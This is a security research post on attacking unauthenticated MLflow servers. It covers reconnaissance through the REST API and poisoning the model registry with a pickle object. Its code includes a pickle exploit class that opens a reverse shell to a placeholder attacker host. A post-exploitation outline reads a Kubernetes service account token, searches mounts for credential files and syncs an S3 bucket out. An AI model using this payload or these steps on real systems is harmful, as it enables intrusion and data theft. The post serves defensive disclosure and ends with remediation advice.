---
title: "MLflow Without Auth Is a Persistent Reconnaissance Platform"
date: 2026-06-29
author: NuClide Research
topic: MLOps security
summary: >-
  An unauthenticated MLflow server hands attackers the full cloud artifact path
  map, researcher identities, and cluster topology before a single credential is
  stolen. A poisoned model version converts that recon into RCE inside the
  training cluster.
abstract: >-
  Two attack chains against MLflow's default no-auth posture. Chain one extracts
  the complete S3 artifact path map and researcher directory structure from the
  REST API -- pre-positioning for the moment credentials surface. Chain two
  registers a poisoned pyfunc model and waits for a researcher to call
  load_model(), triggering pickle deserialization RCE inside a Kubernetes pod
  with a service account JWT in scope.
tags: [mlops, mlflow, supply-chain, pickle, kubernetes, cloud-storage]
featured: false
order: 11
---
MLflow's default configuration ships with no authentication. The tracking server
binds to all interfaces, exposes a full REST API, and returns every experiment's
artifact URI, run parameters, source file paths, and researcher-attributed tags
without a credential check. The assumption is the server lives inside a private
network. When it does not, the attacker gets a reconnaissance platform that most
threat models never account for because MLflow does not look like a high-value
target from the outside.

There are two distinct attack chains against this surface. They target different
failure modes and compound each other.

## The artifact path map is pre-positioning

The first chain does not require credentials, does not write anything, and
triggers no alerts. It extracts the complete cloud storage topology from the
unauthenticated REST API.

Every MLflow experiment has an `artifact_location` field in the SQL backend.
The tracking server returns it verbatim in the experiments list endpoint.

```
GET /api/2.0/mlflow/experiments/list

{
  "experiments": [
    {
      "experiment_id": "686",
      "name": "ldm_v0611",
      "artifact_location": "s3://team-bucket/686",
      ...
    }
  ]
}
```

That is the bucket name. One unauthenticated GET. The runs search endpoint goes
further -- it returns `artifact_uri` per run, which is the full object key, not
just the bucket prefix.

```
GET /api/2.0/mlflow/runs/search  (POST with experiment_ids)

artifact_uri: s3://team-bucket/686/29d20edf332c4c41ab516788ab6e9001/artifacts/
```

Four thousand runs across five hundred experiments -- four thousand S3 keys
extracted without touching the bucket. The bucket itself stays private and
triggers no access logs, because nothing in this chain touches S3.

The same endpoint also returns source tags. `mlflow.source.name` is the
filesystem path of the training script at run creation time. On a shared cluster,
that path is usually the NFS home directory of the researcher who launched the
job.

```
mlflow.source.name: /mnt/public/suxuanyue/ldm_main/train_edm.py
mlflow.source.git.commit: c3573a85889d
mlflow.user: suxuanyue
```

Three fields, automatically populated by the SDK. The attacker gets researcher
directory names, a partial git SHA, and a script path -- all without any active
probe beyond a paginated REST call.

The attack at this stage looks like:

```
T+0m   GET /experiments/list      -> bucket name, experiment naming convention
T+5m   POST /runs/search x 540   -> 4,200 exact S3 artifact keys
T+10m  Parse source tags          -> researcher identities, NFS layout, git commit
T+15m  GitHub search on SHA       -> link to public repo, collaborators, org
T+15m  aws s3 ls --no-sign-request -> confirm bucket is private (expected)
T+15m  Park path map, wait        -> done until credentials surface
```

This is the pre-positioning phase. The credential theft has not happened yet. When
it does -- GitHub secret scan, phishing, leaked .env in a Docker image -- the
attacker does not enumerate S3. They already have every key. The exfil is
immediate.

The gap between "MLflow recon" and "credential exposure" can be months. The
attacker does not need to be present for both. They run the recon once, write the
path map to disk, and check back when credentials show up in monitoring.

## The model registry is an execution primitive

The second chain uses the same unauthenticated surface, but writes instead of
reads. It converts the tracking server into a supply chain attack vector.

MLflow's default configuration permits unauthenticated writes to the model
registry. Creating a registered model, creating a version, and transitioning it
to Production are all POST calls that succeed without credentials on an
unprotected server.

The payload is a Python pickle file masquerading as a pyfunc model artifact. The
MLmodel manifest tells `mlflow.pyfunc.load_model()` to use the pickle loader.
When a researcher loads the model, the pickle is deserialized, and the payload
executes.

```python
class Exploit(object):
    def __reduce__(self):
        cmd = "bash -i >& /dev/tcp/attacker/4444 0>&1"
        return (os.system, (cmd,))
```

That object, serialized as `model.pkl` inside a valid MLmodel directory, is the
full payload. The surrounding structure -- `MLmodel` manifest, Python version
pin, flavor declaration -- makes it indistinguishable from a legitimate
checkpoint in the registry UI.

The model is registered under a name that matches the team's naming convention,
attributed to a researcher username extracted from the source tags in chain one,
with a source path that mirrors a legitimate NFS path from the same extraction.
The run that hosts the artifact shows the researcher's name and script path in the
experiment list. Nothing in the UI flags it.

The trigger is `mlflow.pyfunc.load_model()` called anywhere in the research
pipeline -- an evaluation script, an automated retraining job, a Jupyter notebook.
The researcher does nothing wrong. They pull a model from the registry, which is
the intended workflow.

The payload executes inside whatever environment calls `load_model()`. On a
Kubernetes training cluster:

```
RCE in pod
  -> /var/run/secrets/kubernetes.io/serviceaccount/token (service account JWT)
  -> kubectl --token=$JWT get pods -A (cluster visible, topology already mapped)
  -> NFS mounts: /mnt/public, /mnt/datagen (training data, scripts, other models)
  -> find /mnt -name "*.env" -o -name "credentials*" (S3 credentials)
  -> S3 credentials found -> aws s3 sync s3://team-bucket/ ./exfil/ (full archive)
```

The cluster topology and NFS layout were already enumerated from the run source
tags in phase one. The attacker arrives knowing the pod network, the researcher
directories, and the S3 artifact structure. The JWT is the only new thing chain
two adds.

## Field confirmation

The end-to-end chain was validated against a live MLflow 3.0.0rc0 instance. Key findings
from the exercise that sharpen the threat model:

**Server-side SSRF does not fire.** The tracking server did not make outbound requests
when a model version with an `http://` source URI was registered. Egress was restricted
at the network layer. This is deployment-specific, not a version fix -- other deployments
without egress filtering are SSRF-open. It is also irrelevant to the RCE chain:
`model-versions/create` stores the URI verbatim. The outbound fetch happens when the
victim calls `load_model()` -- from the victim's process, not the server's. Egress
controls on the tracking server do not protect the victim.

**DELETE is not exposed.** `DELETE /registered-models/delete` returns `405 Method Not
Allowed` on this version. A poisoned model version registered during testing could not
be removed via API. The only cleanup path is direct SQL access to the backend database.
This means every successful registry-poison attack requires a manual incident response --
it cannot be undone with an API call.

**The client does the fetch.** This is the architectural fact that makes the attack
durable. The model registry stores a URI. The server never validates it, never fetches
it, and never knows what is at that URI. Every client that loads the model makes an
independent outbound request. Defender controls on the tracking server (egress, firewall,
source URI allowlist) do not protect clients who have already cached the source URI from
a previous API call. The cleanup must happen at the registry layer (delete the version)
before any client loads it.

## Why the registry is more dangerous than the API

The artifact path map from chain one is passive intelligence. It pre-positions
the attacker for a future credential event. Chain two does not need credentials.
It creates an execution primitive inside the trust boundary of the research team.

The model registry sits between every researcher and their models. It is checked
on every evaluation run, every deployment, every automated retraining cycle. A
poisoned version in Production stage is a standing trigger that fires on the next
routine operation.

Defenders who auth-gate the tracking server close both chains cleanly. But the
layered failure is instructive: the metadata layer exposes enough to make the
write attack credible -- same naming convention, same researcher names, same NFS
paths. Without the read, the write is noisy. With the read, it is invisible.

## Remediation

**Immediate.** MLflow ships an authentication plugin since 2.5.0. Enable it.

```bash
mlflow server \
  --backend-store-uri postgresql://... \
  --default-artifact-root s3://... \
  --app-name basic-auth
```

Default admin credentials are `admin/password` -- change them. This closes the
unauthenticated read and write surfaces in one flag.

**Architecture.** Do not expose the tracking server to the internet. It is an
internal coordination service. Put it behind a VPN or private subnet. The
artifact location leak is not a bug that will be patched; the field is
load-bearing. Network isolation is the correct control layer.

**Registry.** Enforce model signatures. MLflow 2.x supports Databricks Unity
Catalog model signing. If you are not on Databricks, run a signing gate in CI:
verify a digest before any model version is promoted to Production. Any unsigned
artifact in Production is a standing finding.

**Cluster.** NetworkPolicy egress allowlists on training pods block the reverse
shell path. Pod-level egress to DNS-only prevents the exfil variant. This is the
last-line defense -- the prior three controls should close the attack before the
pod is involved.
